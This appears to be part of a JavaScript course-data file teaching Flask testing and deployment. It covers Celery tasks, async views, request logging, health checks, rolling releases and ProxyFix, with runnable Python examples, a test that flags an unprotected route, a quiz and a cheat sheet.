          "Three rules save you trouble. Send the task **after** the commit, for otherwise the worker is quicker than the database and does not find loan 4. Tasks can run **twice**, for example if a worker dies just before the confirmation; so note in the database that the reminder has gone out. And do not wait in the view with `.get()`, or you have gained nothing and occupy two processes: answer 202 with an address for the state. For small sites RQ or a table with a `cron` job is enough."],
      c: ["key","Numbers instead of objects, send after the commit, and build tasks so that running twice does no harm."], on: ["work"], o: {"mem":{"l":"Celery","c":["remind.delay(4) before the commit","the worker is quicker","loan 4 does not exist"],"hl":[2]}},
      f: [["work","mem","good","the worker is quicker"]], note: "db.session.commit(); remind.delay(loan.id)", m: ["remind.delay(4) before the commit","the worker is quicker","loan 4 does not exist"] },
    { tag: "CONCEPT", n: "async in Flask", h: "What does `async def` bring in a view?", 
      p: ["Flask accepts `async def` views if you install `flask[async]`. Inside you can fetch three weather services at the same time with `asyncio.gather`, and that is quicker than one after the other. But the worker is **occupied** until the answer is finished: for each request Flask starts an event loop, waits for the view, and closes the loop. So 32 places remain 32 places. Because the loop ends with the request, tasks in the background are cancelled, and a shared async client does not survive to the next request either.",
          "So `async` helps *inside* a request and not with *many* requests. For parallel calls a `ThreadPoolExecutor` does the same without the extra. If you really need thousands of open connections, for chat, live data or long answers of a language model, you need an ASGI framework. **Quart** has the same interface as Flask, only with `await`: `data = await request.get_json()`. It comes from the same organisation, Pallets. An existing app moves step by step, though every extension has to be checked, and for a new API you would look at FastAPI too."],
      c: ["key","`async def` in Flask: parallel inside a request, but the worker stays occupied. Many open connections: Quart."], on: ["run"], o: {"mem":{"l":"async in Flask","c":["1,000 members wait for live data","Flask: 32 places, all occupied","Quart: 1,000 waiting tasks in one process"],"hl":[2]}},
      f: [["run","mem","good","Flask: 32 places, all occupied"]], note: "a, b = await asyncio.gather(fetch(1), fetch(2))", m: ["1,000 members wait for live data","Flask: 32 places, all occupied","Quart: 1,000 waiting tasks in one process"] },
    { tag: "CONCEPT", n: "Eyes", h: "How do you see what the app is doing?", 
      p: ["Set up the logging **before** `create_app` does anything, with `dictConfig`, one line per event to standard output, best as JSON. Give each request a number: `before_request` takes over `X-Request-ID` or makes one, `after_request` sends it back and writes method, endpoint, status and milliseconds. If a member calls and tells you the number on the error page, you find all the lines in seconds. Take `request.endpoint` or the rule for statistics, not the path, or `/tools/1`, `/tools/2` … become thousands of entries.",
          "Two addresses for the machines: `/live` answers at once, the process is alive. `/ready` checks the database with `SELECT 1` and a short time limit; if it answers 503, the load balancer sends nobody here. Do not mix them up, or a short failure of the database restarts all your servers. For errors there are services such as Sentry, which collect the traceback together with the request. Take care that no passwords, cookies or tokens end up in there, nor in the log."],
      c: ["key","One line per request with number, endpoint, status, time. `/live` for the process, `/ready` with database."], on: ["conf"], o: {"mem":{"l":"Eyes","c":["member reads out: error 7f3a","search the log for 7f3a","five lines, with the traceback"],"hl":[2]}},
      f: [["conf","mem","good","search the log for 7f3a"]], note: "app.logger.info(\"%s %s %d %.0f ms\", rid, request.endpoint, status, ms)", m: ["member reads out: error 7f3a","search the log for 7f3a","five lines, with the traceback"] },
    { tag: "CASE", n: "A new version", h: "How do you get it onto the server without a gap?", 
      p: ["Mia puts everything in one image: Python, the locked packages, the code, `gunicorn` as the command, a user without special rights. The tests run in it, and the same image goes onto the server. Then the order: first the **migration**, once and not in every worker, and written so that the old version still runs with it. Then new processes start, `/ready` answers 200, the balancer sends requests there, and only now do the old ones stop.",
          "Stopping needs care as well. The system sends `SIGTERM`; Gunicorn accepts nothing new, lets running requests finish, 30 seconds by default (`--graceful-timeout`), and ends. Celery finishes its tasks in the same way, so tasks should be short. If something is wrong with the new version, go back to the old image: that works because the migration left it a way back. Members notice nothing of all this, and it can be done on a Tuesday morning instead of at midnight on Sunday."],
      c: ["key","One image, migration first and compatible, start new, wait for `/ready`, then let the old ones finish calmly."], on: ["run"], o: {"mem":{"l":"A new version","c":["new workers answer /ready","balancer switches over","SIGTERM: old ones finish their requests and go"],"hl":[2]}},
      f: [["run","mem","good","balancer switches over"]], note: "CMD [\"gunicorn\", \"-w\", \"4\", \"--threads\", \"8\", \"-b\", \"0.0.0.0:8000\", \"tools:create_app()\"]", m: ["new workers answer /ready","balancer switches over","SIGTERM: old ones finish their requests and go"] },
    { tag: "INTERVIEW", n: "Three questions", h: "What will you be asked about running Flask?", 
      p: ["“Is Flask too slow for us?” A convincing answer asks back: what is slow? The framework itself needs well under a millisecond, a query 5, a foreign service 300. So measure first, then add an index, a cache, a queue for slow work, and only then more workers. Flask becomes the wrong choice when thousands of connections stay open. “Why not simply 100 workers?” Because every process needs memory, about 80 to 150 MB, and each one its connections to the database.",
          "“A test is green alone and red together with the others. Why?” Something survives: a global variable, a cache in a module, rows without a rollback, an open application context. The factory is the medicine, since each test gets an app of its own, and `pytest -p no:randomly` or a random order help in the search. “How do you know after a release that everything is fine?” Not by looking at it: the rate of 500s, the time of the slowest percent, and the length of the queue before and after."],
      c: ["key","Measure first. Workers cost memory and connections. Red only together: something survives between the tests."], on: ["conf"], o: {"mem":{"l":"Three questions","c":["page takes 900 ms","3 ms Flask, 40 ms database, 850 ms weather service","cache, not a new framework"],"hl":[2]}},
      f: [["conf","mem","good","3 ms Flask, 40 ms database, 850 ms weather service"]], note: "pytest tests/test_loans.py::test_return   # alone green, together red?", m: ["page takes 900 ms","3 ms Flask, 40 ms database, 850 ms weather service","cache, not a new framework"] },
    { tag: "RECAP", n: "The whole module", h: "What do you take along from Flask?", 
      p: ["Flask is small: routing, request, response, templates, and a context that makes `request` and `g` available. Everything else you choose. The factory builds the app, blueprints divide it, services keep the rules, SQLAlchemy the data. Forms need a CSRF token, JSON a schema and one format for errors. The login loads the member anew each time. Tests go through the client, settings come from the environment, Gunicorn runs behind a proxy, and slow work goes into a queue.",
          "The city has switched over. Twelve districts, 40,000 members, three small servers, and on Tuesday mornings a new version. Ben’s debugger no longer runs anywhere, and a test makes sure of it. Now the overview with all the tools is opened 200 times per second, and each time the database calculates the same thing. That is work for a cache, for locks and queues in Redis, and later for documents and full text search. You meet all of these in the module “NoSQL, Cache & Search from Python”."],
      c: ["key","Flask is small, you put together the rest: deliberately, and with a test."], on: ["test"], o: {"mem":{"l":"The whole module","c":["laptop: flask run","the same code, other environment","server: proxy, Gunicorn, worker, logs"],"hl":[2]}},
      f: [["test","mem","good","the same code, other environment"]], note: "factory → config → blueprints → services → tests → gunicorn", m: ["laptop: flask run","the same code, other environment","server: proxy, Gunicorn, worker, logs"] },
  ],
  code: { title: 'PYTHON', name: "test_tools.py", lib: "Flask 3.1", src: `import os
from flask import Flask, abort, g, jsonify, request, session

def create_app(config=None, *, send_mail=print):
    app = Flask("tools")
    app.config.update(MAX_LOANS=5)                                # 1. defaults
    app.config.from_prefixed_env("TOOLS")                         # 2. environment
    app.config.update(config or {})                               # 3. the test
    key = app.config["SECRET_KEY"]
    if not isinstance(key, str) or len(key) < 16: raise RuntimeError(f"SECRET_KEY: at least 16 characters as text, not {type(key).__name__}")
    loans = {5: ["drill"], 6: []}

    @app.before_request
    def load(): g.user = session.get("user")
    @app.get("/loans")
    def mine(): return jsonify(loans[g.user] if g.user else abort(401))
    @app.post("/loans")
    def lend():
        if g.user is None: abort(401)
        if len(loans[g.user]) >= app.config["MAX_LOANS"]: abort(409)
        loans[g.user].append(request.json["tool"]); send_mail(f"to {g.user}: {request.json['tool']}")
        return jsonify(loans[g.user]), 201
    @app.get("/statistics")
    def statistics(): return jsonify({k: len(v) for k, v in loans.items()})      # somebody forgot the check
    @app.get("/live")
    def live(): return "ok"
    return app

TEST = {"TESTING": True, "SECRET_KEY": "only for the tests"}
def client_for(app, user=None):
    client = app.test_client()
    if user:
        with client.session_transaction() as s: s["user"] = user        # no form, no slow hash
    return client

def test_lend_sends_a_mail():
    mails = []; c = client_for(create_app(TEST, send_mail=mails.append), 5)
    r = c.post("/loans", json={"tool": "saw"})
    assert (r.status_code, r.json) == (201, ["drill", "saw"]) and mails == ["to 5: saw"]
def test_limit():
    c = client_for(create_app(TEST | {"MAX_LOANS": 1}), 5)
    assert c.post("/loans", json={"tool": "saw"}).status_code == 409
def test_each_app_is_fresh():
    assert client_for(create_app(TEST), 5).get("/loans").json == ["drill"]
def test_everything_is_closed():
    app = create_app(TEST); c, public = app.test_client(), {"live", "static"}
    opened = [r.endpoint for r in app.url_map.iter_rules() if "GET" in r.methods and not r.arguments and c.get(r.rule).status_code == 200]
    assert set(opened) <= public, f"open without a login: {sorted(set(opened) - public)}"

for name, test in list(globals().items()):                      # pytest does this better
    if name.startswith("test_"):
        try: test(); print("green", name)
        except AssertionError as e: print("RED  ", name, "–", e)

os.environ["TOOLS_SECRET_KEY"] = "12345678901234567890"
try: create_app()
except RuntimeError as e: print("start refused:", e)`, out: `green test_lend_sends_a_mail
green test_limit
green test_each_app_is_fresh
RED   test_everything_is_closed – open without a login: ['statistics']
start refused: SECRET_KEY: at least 16 characters as text, not int
` },
  codes: [{ title: 'PYTHON', name: "behind_proxy.py", lib: "Flask 3.1", src: `import itertools, logging, sys, time
from flask import Flask, g, request, url_for
from werkzeug.middleware.proxy_fix import ProxyFix

logging.basicConfig(stream=sys.stdout, format="%(levelname)s %(message)s", level=logging.INFO)
numbers = itertools.count(1)
database = {"up": True}

def create_app(proxies):
    app = Flask("tools"); app.config["SECRET_KEY"] = "only for the demo"
    if proxies: app.wsgi_app = ProxyFix(app.wsgi_app, x_for=proxies, x_proto=1, x_host=1)

    @app.before_request
    def start(): g.rid, g.t0 = request.headers.get("X-Request-ID") or f"r{next(numbers)}", time.perf_counter()
    @app.after_request
    def finish(response):
        response.headers["X-Request-ID"] = g.rid
        ms = (time.perf_counter() - g.t0) * 1000
        if request.endpoint != "live": app.logger.info("%s %s %s %d %s", g.rid, request.method, request.endpoint, response.status_code, "quick" if ms < 1000 else "slow")
        return response
    @app.errorhandler(500)
    def broken(e): return f"Something went wrong. Please tell us this number: {g.rid}", 500

    @app.get("/who")
    def who(): return f"{request.remote_addr:12} {url_for('who', _external=True)}"
    @app.get("/broken")
    def fails(): return 1 / 0
    @app.get("/live")
    def live(): return "ok"
    @app.get("/ready")
    def ready(): return ("ok", 200) if database["up"] else ("database", 503)
    return app

# the visitor made up 6.6.6.6, our proxy has appended 9.9.9.9
headers = {"X-Forwarded-For": "6.6.6.6, 9.9.9.9", "X-Forwarded-Proto": "https", "X-Forwarded-Host": "tools.example"}
for proxies in (0, 1, 2):
    print(f"trust {proxies}:", create_app(proxies).test_client().get("/who", headers=headers).text)

logging.getLogger("tools").addFilter(lambda record: setattr(record, "exc_info", None) or True)     # short output for this demo
client = create_app(1).test_client()
r = client.get("/broken", headers={"X-Request-ID": "7f3a"}); print(r.status_code, r.text)
database["up"] = False
print("live", client.get("/live").status_code, "| ready", client.get("/ready").status_code)`, out: `INFO r1 GET who 200 quick
trust 0: 127.0.0.1    http://localhost/who
INFO r2 GET who 200 quick
trust 1: 9.9.9.9      https://tools.example/who
INFO r3 GET who 200 quick
trust 2: 6.6.6.6      https://tools.example/who
ERROR Exception on /broken [GET]
INFO 7f3a GET fails 500 quick
500 Something went wrong. Please tell us this number: 7f3a
INFO r5 GET ready 503 quick
live 200 | ready 503
` }, { title: 'PYTHON', name: "tasks_and_quart.py", norun: true, src: `# Celery 5.7, Gunicorn 27, Quart 0.23 (not run here)
from celery import Celery, Task, shared_task

def init_celery(app):
    class FlaskTask(Task):
        def __call__(self, *args, **kwargs):
            with app.app_context(): return self.run(*args, **kwargs)
    celery = Celery(app.name, task_cls=FlaskTask)
    celery.config_from_object(app.config["CELERY"])          # broker_url, task_ignore_result=True
    celery.set_default(); app.extensions["celery"] = celery
    return celery

@shared_task(bind=True, autoretry_for=(ConnectionError,), retry_backoff=True, max_retries=5, acks_late=True)
def remind(self, loan_id):                                  # the number, not the object
    loan = db.session.get(Loan, loan_id)
    if loan is None or loan.reminded_at: return             # gone, or done already: running twice does no harm
    mailer.send(loan.member.email, "Please bring it back", key=f"remind-{loan_id}")
    loan.reminded_at = now(); db.session.commit()

@bp.post("/loans/<int:id>/remind")
def start(id):
    …
    db.session.commit()                                     # first commit
    remind.delay(id)                                        # then send
    return {"state": url_for(".show", id=id)}, 202

# gunicorn.conf.py
# workers = 4; threads = 8; timeout = 30; graceful_timeout = 30; max_requests = 1000; max_requests_jitter = 100
# celery -A make_celery worker --loglevel INFO

# Quart: the same names, with await, on an ASGI server
from quart import Quart, request
app = Quart("tools")

@app.post("/tools")
async def create():
    data = await request.get_json()
    return {"id": await service.create(data)}, 201

@app.websocket("/live-list")
async def live_list():
    async for change in changes(): await websocket.send_json(change)` }],
  quiz: [["What does `TESTING=True` change for exceptions in views?",["They become a page with 500","They fly through to the test","They are ignored"],1,"So you see the traceback in the test."],["Your app stands behind exactly one proxy. What do you give ProxyFix?",["x_for=1","x_for=0","x_for=10, to be safe"],0,"Trust exactly as many as you have, otherwise visitors can make up the address."],["When do you call remind.delay(loan.id)?",["Before the commit","After the commit","At any time"],1,"Otherwise the worker may be quicker than the database."]],
  cheat: ["Test: `create_app({\"TESTING\": True})`, `app.test_client()`, `client.session_transaction()` instead of the login form.","A test over `app.url_map.iter_rules()` finds each address that is open without a login.","Settings: defaults → `from_prefixed_env(\"TOOLS\")` (reads JSON, `__` for dicts) → test. Check at the start.","Server: `gunicorn -w 4 --threads 8 \"tools:create_app()\"` behind a proxy. Never `flask run --debug`.","`ProxyFix(app.wsgi_app, x_for=1, x_proto=1, x_host=1)`: exactly the number of your own proxies.","Celery: numbers instead of objects, `delay` after the commit, running twice must do no harm, no `.get()` in the view.","`async def` in Flask: parallel inside a request, the worker stays occupied. Many connections: Quart (ASGI).","`/live` without, `/ready` with the database. A number per request in each log line. Migration once, before the new version."],
}),
/* == end flask-testing-deploy == */
};
